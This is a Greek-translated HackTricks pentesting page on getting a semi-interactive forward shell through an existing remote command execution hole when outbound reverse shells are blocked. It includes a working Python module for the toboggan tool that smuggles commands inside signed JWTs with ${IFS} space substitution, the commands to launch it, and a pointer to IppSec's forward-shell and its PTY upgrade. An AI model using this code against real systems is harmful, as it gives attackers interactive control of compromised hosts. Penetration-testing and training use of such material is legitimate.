# <span class="translation-source-anchor" id="forward-shells-over-an-existing-rce-channel"></span>Προώθηση κελύφους μέσω υπάρχοντος καναλιού RCE

{{#include ../banners/hacktricks-training.md}}


Όταν είναι διαθέσιμο το RCE, αλλά ένα αντίστροφο κέλυφος μπλοκάρεται από τείχος προστασίας, NAT ή φιλτράρισμα εξερχόμενης κίνησης, ένα προωθημένο κέλυφος μέσω του καναλιού RCE μπορεί να παρέχει μια ημι-διαδραστική συνεδρία.<sup>[[1]](#references)</sup>

Ένα προτεινόμενο εργαλείο για αυτόν τον σκοπό είναι το [toboggan](https://github.com/n3rada/toboggan.git), το οποίο ενσωματώνει έναν μηχανισμό εκτέλεσης εντολών σε μια διαδραστική συνεδρία.<sup>[[1]](#references)</sup>

Για να χρησιμοποιήσετε το toboggan, δημιουργήστε μια μονάδα Python προσαρμοσμένη στο περιβάλλον RCE του συστήματος-στόχου σας· η διεπαφή της μονάδας αναμένει μια συνάρτηση `execute(command, timeout)` που επιστρέφει την έξοδο της εντολής.<sup>[[1]](#references)</sup> Για παράδειγμα, μια μονάδα με όνομα `nix.py` θα μπορούσε να έχει την εξής δομή:

```python3
import jwt
import httpx

def execute(command: str, timeout: float = None) -> str:
    # Generate JWT Token embedding the command, using space-to-${IFS} substitution for command execution
    token = jwt.encode(
        {"cmd": command.replace(" ", "${IFS}")}, "!rLsQaHs#*&L7%F24zEUnWZ8AeMu7^", algorithm="HS256"
    )

    response = httpx.get(
        url="https://vulnerable.io:3200",
        headers={"Authorization": f"Bearer {token}"},
        timeout=timeout,
        # ||BURP||
        verify=False,
    )

    # Check if the request was successful
    response.raise_for_status()

    return response.text
```

Εκτελέστε τη μονάδα με την τρέχουσα μορφή γραμμής εντολών του toboggan:<sup>[[1]](#references)</sup>

```shell
toboggan nix.py
```

Έτσι ξεκινά η διαδραστική συνεδρία. Για το ενσωματωμένο backend του Burp Suite, χρησιμοποιήστε `toboggan --request burp_request.xml`· για backend που χρησιμοποιεί περιτύλιγμα εντολών, χρησιμοποιήστε `toboggan --exec-wrapper '<command_template>'`.<sup>[[1]](#references)</sup>

Μια άλλη δυνατότητα είναι η υλοποίηση προωθημένου κελύφους του `IppSec` [**https://github.com/IppSec/forward-shell**](https://github.com/IppSec/forward-shell).<sup>[[2]](#references)</sup>

Θα χρειαστεί να τροποποιήσετε τα ακόλουθα μέρη:<sup>[[2]](#references)</sup>

- Το URL του ευάλωτου κεντρικού υπολογιστή
- Το πρόθεμα και το επίθημα του payload σας (αν υπάρχουν)
- Ο τρόπος αποστολής του payload (κεφαλίδες; δεδομένα; πρόσθετες πληροφορίες;)

Στη συνέχεια, μπορείτε να **στείλετε εντολές** ή να χρησιμοποιήσετε την εντολή **`upgrade`** για να αποκτήσετε ένα πλήρες PTY· η υλοποίηση ελέγχει την έξοδο ανά περίπου 1,3 δευτερόλεπτα.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [έλκηθρο](https://github.com/n3rada/toboggan)
- [2] [αντίστροφο κέλυφος](https://github.com/IppSec/forward-shell)

{{#include ../banners/hacktricks-training.md}}
